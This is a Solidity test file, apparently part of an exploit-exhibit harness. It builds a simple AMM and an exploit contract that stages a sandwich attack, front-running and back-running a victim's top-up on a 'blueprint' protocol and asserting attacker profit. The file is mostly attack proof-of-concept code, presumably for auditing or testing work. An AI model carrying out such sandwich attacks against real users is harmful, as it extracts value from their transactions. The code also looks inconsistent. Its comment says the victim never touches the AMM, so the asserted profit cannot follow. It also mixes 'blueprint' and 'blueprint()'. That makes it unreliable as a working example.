// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract SimpleAMM_9116_L05_r2 {
    MockERC20 public token0;
    MockERC20 public token1;
    uint256 public reserve0;
    uint256 public reserve1;

    constructor(MockERC20 _t0, MockERC20 _t1) {
        token0 = _t0;
        token1 = _t1;
    }

    function addLiquidity(uint256 a0, uint256 a1) external {
        token0.transferFrom(msg.sender, address(this), a0);
        token1.transferFrom(msg.sender, address(this), a1);
        reserve0 += a0;
        reserve1 += a1;
    }

    function swap1for0(uint256 a1) external returns (uint256 out) {
        token1.transferFrom(msg.sender, address(this), a1);
        uint256 newR1 = reserve1 + a1;
        out = (a1 * reserve0) / newR1;
        reserve1 = newR1;
        reserve0 -= out;
        token0.transfer(msg.sender, out);
    }

    function swap0for1(uint256 a0) external returns (uint256 out) {
        token0.transferFrom(msg.sender, address(this), a0);
        uint256 newR0 = reserve0 + a0;
        out = (a0 * reserve1) / newR0;
        reserve0 = newR0;
        reserve1 -= out;
        token1.transfer(msg.sender, out);
    }
}

contract Exploit_9116_L05_r2 is ExhibitHarness {
    SimpleAMM_9116_L05_r2 amm;
    MockERC20 quoteToken;
    address victim;
    address attacker;

    function exploit() internal override {
        quoteToken = new MockERC20();
        amm = new SimpleAMM_9116_L05_r2(mockToken, quoteToken);

        mockToken.mint(address(this), 100000e18);
        quoteToken.mint(address(this), 100000e18);
        mockToken.approve(address(amm), type(uint256).max);
        quoteToken.approve(address(amm), type(uint256).max);
        amm.addLiquidity(10000e18, 10000e18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        victim = address(0xBEEF);
        attacker = address(0xCAFE);
        mockToken.mint(victim, 1000e18);
        quoteToken.mint(attacker, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint()), type(uint256).max);
        vm.prank(attacker);
        quoteToken.approve(address(amm), type(uint256).max);
        vm.prank(attacker);
        mockToken.approve(address(amm), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(quoteToken));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        uint256 attackerQuoteBefore = quoteToken.balanceOf(attacker);

        // front-run: attacker buys mockToken with quoteToken, pushing price up
        vm.prank(attacker);
        amm.swap1for0(100e18);

        // victim top-up (does not touch the AMM at all)
        vm.prank(victim);
        blueprint.userTopUp(address(mockToken), 100e18);

        // back-run: attacker sells all mockToken back for quoteToken
        uint256 mockBal = mockToken.balanceOf(attacker);
        vm.prank(attacker);
        amm.swap0for1(mockBal);

        uint256 attackerQuoteAfter = quoteToken.balanceOf(attacker);
        assertGt(attackerQuoteAfter, attackerQuoteBefore, "no sandwich profit");
    }

    function bluePrint() internal view returns (address) {
        return address(blueprint);
    }
}

